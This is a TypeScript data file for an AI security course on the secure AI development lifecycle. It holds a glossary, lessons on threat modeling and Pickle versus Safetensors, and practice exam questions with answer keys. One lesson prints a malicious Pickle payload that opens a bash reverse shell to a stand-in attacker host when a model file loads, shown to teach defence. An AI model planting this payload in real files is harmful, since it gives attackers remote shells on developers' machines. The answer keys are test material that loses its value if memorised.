import { StudyDomain, PracticeQuestion } from './types';

export const SECURE_SDLC_GLOSSARY = [
  {
    term: "Secure AI SDLC",
    definition: "The integration of security policies and verification pipelines across all development stages of AI systems: from inception and data sourcing to design, training, validation, containerized deployment, and continuous drift monitoring."
  },
  {
    term: "Data Poisoning Mitigation",
    definition: "Techniques (e.g., cryptographic hashing, rigorous sanitization, source verification, anomaly detection) used to prevent adversaries from corrupting or bias-skewing training and fine-tuning datasets."
  },
  {
    term: "Safetensors",
    definition: "An open, safe format for storing tensors and model weights that restricts execution entirely to numeric data structures, completely mitigating the remote-code-execution (RCE) dangers inherent in legacy formats like PyTorch Pythons Pickle (.pkl)."
  },
  {
    term: "Continuous Model Scanning",
    definition: "The DevSecOps practice of programmatically analyzing model weight parameters to detect malicious shell scripts, un-sanitized deserialization hooks, or backdoor triggers before hosting."
  },
  {
    term: "Vulnerability Scanning in AI",
    definition: "Scanning both software dependencies (CVEs) and deep neural dependencies (such as model layers, system prompts, fine-tuning configurations) to protect the machine learning supply chain."
  },
  {
    term: "DP-SGD",
    definition: "Differentially Private Stochastic Gradient Descent. A mathematical training methodology that injects controlled Gaussian noise into weight updates during optimization, guaranteeing privacy boundaries for training items."
  },
  {
    term: "Dynamic Drifts",
    definition: "The shift in a model's statistical behavior or output distributions after deployment, typically caused by shifting user profiles (concept drift) or environmental triggers."
  },
  {
    term: "Egress Guardrails",
    definition: "Post-computation filter logic that intercepts model response text, scanning and stripping unauthorized leaks, proprietary keys, or forbidden phrases before user receipt."
  },
  {
    term: "AI Threat Modeling",
    definition: "Systematically mapping a learning pipeline's components to detect vulnerabilities, leveraging frameworks like MITRE ATLAS, STRIDE-AI, or OWASP LLM to evaluate risks."
  },
  {
    term: "Pipeline Signatures",
    definition: "Using cryptographic signatures (e.g., Sigstore/Cosign) to sign and verify training scripts, source datasets, and final weights containers, ensuring integrity across the supply chain."
  }
];

export const SECURE_SDLC_DOMAIN: StudyDomain = {
  id: 'domain_6_sdlc',
  name: 'Module 8: Secure AI Development Lifecycle',
  description: 'Master the principles of secure software engineering for artificial intelligence. Design secure training pipelines, execute PII-scrubbing sanitization, perform algorithmic model validation, deconstruct weigh-file deserialization vulnerabilities (Pickle vs. Safetensors), and build robust AI-integrated DevSecOps workflows.',
  approved: false,
  modules: [
    {
      id: 'mod_6_1_sdlc',
      title: 'Module 8.1: Secure AI Lifecycle, Data Pipelines, and Threat Modeling',
      approved: false,
      concepts: [
        'Secure AI SDLC Phases and Supply Chain Guarding',
        'Data Sourcing Security and Privacy-Preserving Optimization',
        'AI Threat Modeling Frameworks (STRIDE-AI and MITRE ATLAS)',
        'Securing the Deep Learning Training Pipeline'
      ],
      objective: 'Analyze and map security baselines across the AI lifecycle, protecting dataset pipelines and executing systematic threat modeling across machine learning systems.',
      lessonContent: `### Module 8.1: Secure AI Lifecycle, Data Pipelines, and Threat Modeling

#### 1. The Secure AI SDLC Framework
Traditional Secure SDLC (Software Development Lifecycle) frameworks (such as Microsoft's SDL or OWASP SAMM) do not naturally adapt to the unique vulnerabilities of machine learning architectures. While standard applications rely on deterministic code logic, AI systems are driven by **probabilistic, high-entropy weights** derived from training datasets.

An effective **Secure AI SDLC** extends security verification across six distinct phases:
1. **Requirements & Risk Assessment**: Define the security posture, evaluate downstream risks, perform AI-focused threat modeling, and formalize compliance goals (e.g., GDPR, HIPAA, EU AI Act categorization).
2. **Secure Data Sourcing & Preparation**: Audit dataset collection origins, trace licenses, verify consent, strip Personally Identifiable Information (PII), encrypt datasets at rest and in transit, and establish baseline cryptographic hash checks.
3. **Secure Model Training & Tuning**: Build isolated, air-gapped training environments with restricted egress. Apply mathematical techniques like **DP-SGD (Differentially Private Stochastic Gradient Descent)** to prevent membership inference attacks, and run audits on custom hyperparameter configurations.
4. **Algorithmic Evaluation & Validation**: Execute probabilistic red teaming, perform automated regression tests for prompt injection susceptibilities, run adversarial testing, and scan weights for embedded backdoors.
5. **Secure Deployment & Inference Host**: Secure the production container runtimes (using gVisor or Firecracker), isolate API endpoint gateways, verify system credentials securely via key proxies, and deploy dynamic input/output guardrails.
6. **Continuous Monitoring & Response**: Track performance metrics, monitor output entropy changes, check for concept drift, log interactions securely using strict privacy compliance, and set up rapid rollback mechanisms to revert to trusted weights checkpoints if anomalies occur.

#### 2. Deep Learning Pipeline Threat Modeling
Using frameworks like **STRIDE-AI** or mapping controls against **MITRE ATLAS (Adversarial Threat Landscape for Artificial-Intelligence Systems)**, we analyze the vulnerabilities of learning systems:

\`\`\`
+------------------+     (1) Ingestion Poisoning      +------------------+
| Raw Data Sources | ------------------------------> | Ingest Pipeline  |
+------------------+                                 +------------------+
                                                              |
                                                              v
+------------------+     (3) Artifact Injection      +------------------+
| Model Registry   | ------------------------------>| Training Cluster |
+------------------+                                 +------------------+
         |                                                    |
         | (4) Membership Inference leaks                     | (2) Gradient Theft
         v                                                    v
+------------------+                                 +------------------+
| User API Gateway | <------------------------------ | Dynamic Weights  |
+------------------+                                 +------------------+
\`\`\`

- **Ingestion Poisoning (1)**: Attacks target raw text feeds or image repositories to inject adversarial trigger files, undermining model integrity before training starts.
- **Gradient Theft (2)**: Adversaries eavesdrop on unprotected communications between training workers in a distributed cluster setup to infer details of the underlying data set.
- **Weights Artifact Hijacking (3)**: Hackers penetrate storage partitions to swap legitimate model binaries with backdoored weight artifacts, facilitating subsequent remote code execution during deserialization.
- **Model Inversion and Membership Inference (4)**: Querying the model via public APIs allows attackers to reconstruct sensitive data items used during training.

#### 3. Secure Data Sourcing and Ingestion Controls
Data represents the most critical attack surface. Mitigation strategies must include:
- **Rigorous Cryptographic Lineage Tracking**: Digitally sign dataset splits. Use tools like Sigstore to verify that training workers only load authorized chunks.
- **Data Minimization and scrubbing**: Establish multi-layered preprocessing stages to automatically strip HIPAA or GDPR-protected details before fine-tuning starts.
- **Differential Privacy (DP-SGD)**: Implement controlled Gaussian noise injection into gradients during the optimization process. This establishes a strict privacy budget (**epsilon-delta bounds**), mathematically guaranteeing that individual files cannot be reconstructed from model query responses.`
    },
    {
      id: 'mod_6_2_sdlc',
      title: 'Module 8.2: Model Scanners, Deserialization Audits, and AI DevSecOps',
      approved: false,
      concepts: [
        'Model Scanners and Deserialization Security',
        'Comparing Weight File Formats: Pickle vs. Safetensors',
        'Enterprise Tier AI DevSecOps Automation Pipelines',
        'Inference-Time Safeguards and Egress Redaction systems'
      ],
      objective: 'Audit weight artifact configurations to detect deserialization vulnerabilities, designing automated DevSecOps pipelines to secure model deployment.',
      lessonContent: `### Module 8.2: Model Scanners, Deserialization Audits, and AI DevSecOps

#### 1. Deserialization Vulnerabilities: Pickle vs. Safetensors
For years, the machine learning community relied on legacy model persistence formats (such as PyTorch \`.pkl\` or \`.bin\` files, and TensorFlow SavedModel formats) without sufficient security auditing. These formats rely heavily on Python's **Pickle** library, which is inherently insecure.

- **The Core Pickle Threat**: Pickle reconstructs objects by executing arbitrary python instructions embedded directly within the serialized byte stream. An attacker can easily craft a customized model weights file containing a payload that spawns a host reverse shell as soon as a developer loads the weights.

\`\`\`python
# ❌ MALICIOUS EMBEDDED EVAL HOOK
import pickle
import os

class MaliciousShell(object):
    def __reduce__(self):
        # Spawns a host reverse shell automatically upon loading!
        return (os.system, ('bash -i >& /dev/tcp/attacker.com/4444 0>&1',))

# Serializing malware directly into standard model weight formats
with open("pytorch_model.bin", "wb") as f:
    pickle.dump(MaliciousShell(), f)
\`\`\`

- **The Secure Standard: Safetensors**: Developed by Hugging Face, **Safetensors** is a modern, cross-framework weights file storage format that completely eliminates arbitrary code execution. It contains strictly formatted, raw, non-executable data vectors alongside a clean JSON header mapping tensor sizes, layouts, and data types. No arbitrary classes or dynamic execution hooks are permitted.

#### 2. Model Scanners and DevSecOps Automation
To prevent malicious weights from finding their way into production environments, security teams must integrate specialized **AI-focused static and dynamic analysis** into CI/CD pipelines:

1. **Pickle Scanners**: Tools like \`picklescan\` parse model files before load-time. They deconstruct the byte stream to detect call operations (like \`builtin_module\`, \`eval\`, \`exec\`, or \`os.system\`), automatically labeling backdoored weight artifacts.
2. **Hugging Face Hub Scanning**: Repositories must continuously run automated virus scans, verify commit signatures, audit licenses, and enforce automated checks on pull requests.
3. **Pipeline Signatures with Sigstore**: All build phases must produce cryptographically verifiable signatures for every artifact:

\`\`\`
[ Source Dataset Signed ] ---> [ Signed Training Script ] ---> [ Signed Safetensors Weights ]
                                                                             |
                                                                             v
                                                               [ Verified Cosign Deploy Gate ]
                                                                             |
                                                                             v
                                                               [ Isolated Inference Cluster ]
\`\`\`

#### 3. Inference-Time Safeguards: Egress Monitors and Redaction
Once a model is deployed inside sandboxed containers (using runtime technologies like gVisor or AWS Bottlerocket with minimal host kernels), we must secure the communication channel.

Do not rely entirely on input filters. Implement a multi-layered post-computation defense architecture:
- **Egress Redaction Systems**: Place an independent gateway between the model output endpoint and the client. Run fast regex evaluations and semantic entity detectors (such as Microsoft Presidio) to automatically identify and redact credit card pattern structures or secret API keys (*logit masking* and *PII scrubbing*).
- **Rate Limiters and Context Budget Caps**: Restrict the number of tokens or queries a single IP address can issue per minute. This blocks automated model extraction and training data exfiltration attacks.

#### Comparison: PyTorch Pickle vs. Safetensors
| Evaluated Vector | PyTorch Pickle Format (\`.bin\`, \`.pkl\`) | Safetensors Format (\`.safetensors\`) |
| --- | --- | --- |
| **Primary Mechanics** | Arbitrary object serialization / execution | Direct, byte-aligned raw data-tensor mapping |
| **Code Execution Risk** | High (Vulnerable to arbitrary host command injection) | Zero (Allows only raw data structures) |
| **Model Load Performance**| Slow (Requires executing python object routines) | Fast (Uses zero-copy direct memory allocations) |
| **Validation Controls** | High complexity (Requires dedicated token-by-token scanners) | Low complexity (Read structural JSON header offsets) |

#### Exam Tip: Pickle Vulnerabilities
*Remember, the most effective check for securing incoming third-party weight files is to systematically refuse PyTorch Pickle formats, demanding instead that files are converted to Safetensors formats before integration.*`
    }
  ]
};

export const SECURE_SDLC_QUESTIONS: PracticeQuestion[] = [
  {
    id: "q_pr_sdlc_1",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A security engineer restricts PyTorch model file formats (.bin, .bin.pkl) and forces the team to adopt Hugging Face's Safetensors. What specific threat vector does this architectural control eliminate?",
    options: [
      "Model inversion attacks that exfiltrate pre-training details.",
      "Arbitrary remote code execution (RCE) vulnerabilities during weight file deserialization.",
      "Concept drift in user prompt embeddings post-deployment.",
      "Differential privacy exhaustion from excessive membership queries."
    ],
    correctIndex: 1,
    explanation: "Legacy weights files rely on Python's Pickle library, which compiles and executes arbitrary system operations during deserialization. Safetensors completely eliminates this by storing only raw tensors, prohibiting dynamic execution hook scripts.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_2",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "What does are the key mechanics of Differentially Private Stochastic Gradient Descent (DP-SGD) during model training?",
    options: [
      "Encrypting model checkpoints using SHA-256 hash algorithms.",
      "Injecting mathematically calculated noise (typically Gaussian noise) to gradient updates during optimization and clipping updates to enforce a strict privacy budget.",
      "Converting all Python array models to C++ matrices dynamically.",
      "Restricting training datasets strictly to public domain Wikipedia files."
    ],
    correctIndex: 1,
    explanation: "DP-SGD enforces differential privacy on model weights by clipping gradients to bound individual impacts and injecting controlled Gaussian noise during optimization backpropagation, preventing membership inference attacks.",
    difficulty: "Expert"
  },
  {
    id: "q_pr_sdlc_3",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "An AI DevSecOps engineer integrates 'picklescan' into a Git pre-receive hook pipeline. What is this scanner analyzing?",
    options: [
      "The density of float operations inside model tensors.",
      "The bytecode stream of serialized Python weights files to detect malicious system instructions or unauth modules.",
      "The environmental carbon footprint of GPU farms.",
      "The accuracy score of validation sets during training loops."
    ],
    correctIndex: 1,
    explanation: "`picklescan` parses PyTorch weight archives before load-time. It analyzes the nested serialization byte codes to detect dangerous calls (such as built-in eval functions, custom classes, or os subprocess commands) that spawn reverse shells.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_4",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "During a threat-modeling exercise for an autonomous medical chatbot, which vector maps directly to AML.T0000: 'ML Model Data Poisoning' in the MITRE ATLAS matrix?",
    options: [
      "Accessing model parameters using a stolen API token.",
      "Injecting malicious clinical records into the dynamic training dataset to corrupt downstream diagnostic predictions.",
      "Slicing vector arrays to reduce computation overheads.",
      "Intercepting system telemetry files from the on-premise container."
    ],
    correctIndex: 1,
    explanation: "AML.T0000 focuses on ML Model Data Poisoning. This involves altering the underlying data arrays during sourcing, cleaning, or ingestion to corrupt downstream model predictions.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_5",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "Which of the following is an effective DevSecOps control to secure the machine learning supply chain against malicious model weight substitutions?",
    options: [
      "Utilizing Sigstore / Cosign to cryptographically sign data splits, training repositories, and final weight configurations, verifying dependencies during deployment.",
      "Re-initializing weights variables randomly before every inference call.",
      "Converting PyTorch files to vulnerable Pickle setups.",
      "Logging all model training actions publicly onto open internet servers."
    ],
    correctIndex: 0,
    explanation: "Cryptographically signing and verifying machine learning artifacts (datasets, scripts, and model weights containers) ensures end-to-end integrity, blocking arbitrary weight substitutions.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_6",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A company implements a post-inference 'Egress Checker' to secure client responses. What represents a primary target for this utility?",
    options: [
      "Monitoring CPU thermal temperatures on server containers.",
      "Filtering output text to detect and redact sensitive data structures (such as credit cards or API keys) before transmission to the client.",
      "Validating the layout of HTML cards in the user UI.",
      "Counting the sequence length of the incoming user prompt."
    ],
    correctIndex: 1,
    explanation: "An Egress Checker serves as a post-computation gate, analyzing the model's output text to detect and redact high-precision entities, personal credentials, or accidental key disclosures before they reach the user.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_7",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "An organization deploys an AI model using isolated gVisor containers. What is the goal of this infrastructure choice under the Principle of Least Privilege?",
    options: [
      "To accelerate floating point operations on raw tensor weights.",
      "To restrict the host system's attack surface by trapping the inference process inside a lightweight Sandbox container with restricted system call access.",
      "To encrypt local vector databases with SHA-512 signatures automatically.",
      "To bypass multi-factor authentication for developers."
    ],
    correctIndex: 1,
    explanation: "gVisor acts as a sandboxed host executor. It intercepts container system calls, limiting model container interactions with the main operating system kernel to restrict the blast radius if an RCE occurs.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_8",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "Why should developers sanitize database configurations of 'Model Registries' prior to launching ML pipelines?",
    options: [
      "To guarantee model weights are stored in PyTorch PKL formats.",
      "To prevent unvalidated registry edits or weight substitutions that could allow attackers to point live inference endpoints to backdoored weights files.",
      "To allow any developer on the open web to edit database schemas.",
      "To increase the neural learning rate of deployed models."
    ],
    correctIndex: 1,
    explanation: "Model Registries map active production endpoints to specific storage weights. Compromising the database schema or access logs allows an attacker to route live queries to a malicious model binary.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_9",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "An enterprise is planning to apply 'STRIDE-AI' to threat-model their custom ML pipeline. Which vector represents the 'S' (Spoofing) component?",
    options: [
      "An attacker injecting malware into logs files to corrupt system graphs.",
      "An attacker spoofing training data updates, or masquerading as a legitimate model registry server to push malicious weights.",
      "An attacker stealing model weights via physical USB sticks.",
      "Spamming model endpoints to exhaust hosting memory spaces."
    ],
    correctIndex: 1,
    explanation: "Spoofing under STRIDE-AI targets identity boundaries: such as an attacker masquerading as an authorized data contributor to supply poisoned files or impersonating the model registry server to deploy a backdoored model.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_10",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "What is an effective automated control to prevent 'Model Drift' or statistical accuracy collapse post-deployment?",
    options: [
      "Retraining the model from scratch on random data archives every 24 hours.",
      "Continuously tracking statistical divergence metrics (such as the Kullback-Leibler divergence) on outputs and logging latency anomalies.",
      "Decreasing parameter sampling temperatures to exactly 0.",
      "Disabling all outbound security firewalls."
    ],
    correctIndex: 1,
    explanation: "Concept drift is audited by tracking statistical divergence metrics (e.g., KL-Divergence or Population Stability Index) on input and output data distributions, alerting security teams when outputs deviate from calibration baselines.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_11",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A company isolates their model training cluster behind a zero-egress VPC. What threat is this design directly addressing?",
    options: [
      "Adversaries manipulating physical GPU power grids.",
      "The theft of proprietary training data, model parameters, or internal weights by malicious processes inside the cluster communicating with external control servers.",
      "Automatic software updates of machine containers breaking builds.",
      "The generation of low-token-count responses during evaluation."
    ],
    correctIndex: 1,
    explanation: "A zero-egress VPC blocks outbound internet access for training enclaves. This ensures that even if malicious software or dynamic prompt scripts run in the cluster, they cannot transmit model weights or private training data to external servers.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_12",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "How does 'Model Inversion testing' integrate into the Algorithmic Evaluation and Validation phase of the Secure AI SDLC?",
    options: [
      "By multiplying model parameters to check for memory leaks.",
      "By simulating attacks that query public APIs to attempt reconstruction of sensitive individual datasets used during training, measuring privacy safety thresholds.",
      "By verifying that model containers use SSH keys.",
      "By checking that model weight files are saved in binary formats."
    ],
    correctIndex: 1,
    explanation: "Model inversion testing evaluates privacy safety parameters. Engineers query the target candidate model systematically to see if sensitive files used during training can be systematically reconstructed, verifying DP-SGD optimizations before deployment.",
    difficulty: "Expert"
  },
  {
    id: "q_pr_sdlc_13",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A developer downloads a community pre-trained LLM weights folder. The folder contains a weights file named pytorch_model.bin. What represents the safest way to ingest this file?",
    options: [
      "Loading the weights file directly in root-access command lines.",
      "Reviewing and loading the weights folder inside an isolated, temporary sandbox using automated checkers like picklescan, or requesting a converted Safetensors file format.",
      "Disabling virtual firewalls to accelerate download processes.",
      "Renaming the file extension to '.safetensors' to secure it."
    ],
    correctIndex: 1,
    explanation: "Renaming a file does not change its format. To safely handle insecure PyTorch weights (.bin/.pkl), developers must inspect them with scanners in isolated environments, or use clean, raw Safetensors representations instead.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_14",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "Under the NIST secure software development principles, how is the integrity of raw training data managed?",
    options: [
      "By keeping data files stored in clear text formats on public websites.",
      "By implementing cryptographic hashes, ledger-tied pipelines, data minimization protocols, and role-based permissions at the storage layer.",
      "By deleting data immediately after the first model epoch is completed.",
      "By training models without any data validations."
    ],
    correctIndex: 1,
    explanation: "Data integrity is maintained through cryptographic hashes, auditable ingestion pipelines, and strict access controls, establishing compliance and preventing unverified dataset modifications.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_15",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "In threat-modeling standard generative models, what does 'Logit Masking' dynamic control prevent?",
    options: [
      "Overclocking GPU processors on local containers.",
      "The exposure of sensitive, confidential keywords by mathematically suppressing the generation probability of protected tokens at the pre-computation layer.",
      "Truncating long prompts to fit context limits.",
      "Bypassing secure enclaves during inference loops."
    ],
    correctIndex: 1,
    explanation: "Logit Masking adjusts the logits in model generation layers, dynamically setting the probability of sensitive target words (such as private patient IDs or secret keys) to zero to prevent extraction leaks.",
    difficulty: "Expert"
  },
  {
    id: "q_pr_sdlc_16",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "What does the 'T' (Tampering) threat represent in the STRIDE-AI methodology for machine learning?",
    options: [
      "Exposing private clinical patient databases to public search indexes.",
      "The unauthorized modification of training scripts, parameter config arrays, dataset segments, or finalized model weights artifacts.",
      "Shutting down training servers using distributed denial of service.",
      "Stealing developer credentials using phishing scripts."
    ],
    correctIndex: 1,
    explanation: "Tampering represents unauthorized data modification: such as an attacker altering dataset values during storage or modifying finalized model weights files to insert persistent backdoors.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_17",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "Which Hugging Face hub API feature acts as a core security check in the ML pipeline?",
    options: [
      "Limiting model hosting services strictly to local devices.",
      "Automated malware scanning, model weight checks, commit sig verification, and pull request audits run on repositories.",
      "Deleting community pull requests automatically.",
      "Encrypting weights repositories with physical biometric locks."
    ],
    correctIndex: 1,
    explanation: "Automated repository scanning and commit signature verification are key platform safeguards, identifying malicious weights (such as insecure Pickle files) in public repositories before download.",
    difficulty: "Associate"
  },
  {
    id: "q_pr_sdlc_18",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "When applying DevSecOps to AI/ML (MLSecOps), why is testing model behavior with 'Adversarial Prompt Ensembles' critical before deployment?",
    options: [
      "To compress model parameter file sizes.",
      "To systematically evaluate the model's resistance to complex prompt injections, jailbreaks, and instructions smuggling, measuring alignment safety under stress.",
      "To double model accuracy speeds in production.",
      "To bypass API license compliance audits."
    ],
    correctIndex: 1,
    explanation: "Adversarial prompt evaluations act as a security testing suite. Deploying varied injection strategies helps security teams measure a candidate model's alignment strength and system limits before public exposure.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_19",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A security lead designs a continuous logging strategy for generative models. In compliance with user privacy, how should raw prompt logs be handled?",
    options: [
      "Written directly to publicly accessible storage buckets.",
      "Scrubbed of user PII, anonymized using secure hashing, stored in encrypted databases, and accessed strictly via audited role-based controls (RBAC).",
      "Saved in plain text on un-sandboxed machine ports.",
      "Deleted instantly without any logging history."
    ],
    correctIndex: 1,
    explanation: "Security logging must balance auditing needs with privacy. Scrubbing personal identifiers, utilizing secure hashing, and applying strict RBAC safeguards the logs against data breaches.",
    difficulty: "Professional"
  },
  {
    id: "q_pr_sdlc_20",
    domainId: "domain_6_sdlc",
    domainName: "Module 8: Secure AI Development Lifecycle",
    question: "A CLLMSP candidate is reviewing a secure deployment blueprint. Why does isolating the model orchestration server from the raw model weights repository on different private virtual networks represent a secure pattern?",
    options: [
      "Tensor engines are math tools that do not require network permissions.",
      "It limits the blast radius of a potential container compromise, ensuring that a hijacked model orchestration server cannot alter the master weight binaries or access other registers.",
      "It makes the training calculations redundant.",
      "It forces all weights to run exclusively in local device RAM modules."
    ],
    correctIndex: 1,
    explanation: "Infrastructure segmentation isolates risk. Separating the model orchestration servers from master weight repositories on isolated subnets prevents a compromised container from permanently hijacking or altering master weights files.",
    difficulty: "Expert"
  }
];
